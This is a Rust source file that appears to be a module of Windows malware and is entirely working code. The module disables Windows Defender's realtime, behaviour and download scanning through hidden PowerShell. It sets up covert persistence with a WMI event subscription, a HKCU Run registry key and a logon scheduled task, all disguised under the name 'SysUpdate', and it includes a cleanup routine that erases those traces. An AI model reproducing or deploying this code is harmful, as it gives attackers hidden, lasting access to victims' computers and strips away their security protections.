use std::process::Command;
use windows::core::PCWSTR;
use windows::Win32::System::Registry::{RegOpenKeyExW, RegSetValueExW, RegDeleteValueW, RegCloseKey, HKEY_CURRENT_USER, KEY_SET_VALUE, REG_SZ};

fn is_admin() -> bool {
    let out = Command::new("cmd.exe").args(["/C", "net session >nul 2>&1 && echo ADMIN || echo NO"]).output();
    match out {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    }
}

pub fn setup_persistence() {
    if is_admin() {
        disable_defender();
        setup_wmi_persistence();
    } else {
        setup_run_key();
        setup_scheduled_task_user();
    }
}

pub fn disable_defender() {
    if !is_admin() { return; }
    let ps_script = r#"
        try {
            Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;
        } catch {}
    "#;
    let _ = Command::new("powershell").args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", ps_script]).spawn();
}

pub fn setup_wmi_persistence() {
    if !is_admin() { return; }
    let exe_path = std::env::current_exe().unwrap_or_default();
    let path_str = exe_path.to_str().unwrap_or_default().replace('\'', "''");
    let ps_script = format!(
        r#"
        try {{
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; CommandLineTemplate='{path}'}}
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        }} catch {{}}
        "#,
        path = path_str
    );
    let _ = Command::new("powershell").args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps_script]).spawn();
}

pub fn setup_run_key() {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    let subkey_w: Vec<u16> = "Software\\Microsoft\\Windows\\CurrentVersion\\Run".encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = "SysUpdate".encode_utf16().chain(std::iter::once(0)).collect();
    let value_w: Vec<u16> = path_str.encode_utf16().chain(std::iter::once(0)).collect();
    let value_bytes: Vec<u8> = value_w.iter().flat_map(|&w| w.to_le_bytes()).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            // windows 0.52: 6 args (hkey, valuename, u32 reserved, type, Option<*const u8>, u32 len)
            let _ = RegSetValueExW(
                hkey,
                PCWSTR(valname_w.as_ptr()),
                0u32,
                REG_SZ,
                Some(value_bytes.as_ptr() as *const u8),
                value_bytes.len() as u32,
            );
            let _ = RegCloseKey(hkey);
        }
    }
}

pub fn setup_scheduled_task_user() {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    let cmd = format!("schtasks /create /tn \"SysUpdate\" /tr \"\\\"{}\\\"\" /sc onlogon /rl limited /f", path_str);
    let _ = Command::new("cmd.exe").args(["/C", &cmd]).spawn();
}

pub fn cleanup_all() {
    let ps = r#"
        try {
            Get-WmiObject __EventFilter -Namespace root\subscription -Filter "Name='SysUpdate'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject CommandLineEventConsumer -Namespace root\subscription -Filter "Name='SysUpdate'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject __FilterToConsumerBinding -Namespace root\subscription -ErrorAction SilentlyContinue | Where-Object { $_.Filter.Name -eq 'SysUpdate' } | Remove-WmiObject -ErrorAction SilentlyContinue
        } catch {}
    "#;
    let _ = Command::new("powershell").args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", ps]).output();
    let subkey_w: Vec<u16> = "Software\\Microsoft\\Windows\\CurrentVersion\\Run".encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = "SysUpdate".encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            let _ = RegDeleteValueW(hkey, PCWSTR(valname_w.as_ptr()));
            let _ = RegCloseKey(hkey);
        }
    }
    let _ = Command::new("cmd.exe").args(["/C", "schtasks /delete /tn \"SysUpdate\" /f"]).output();
}
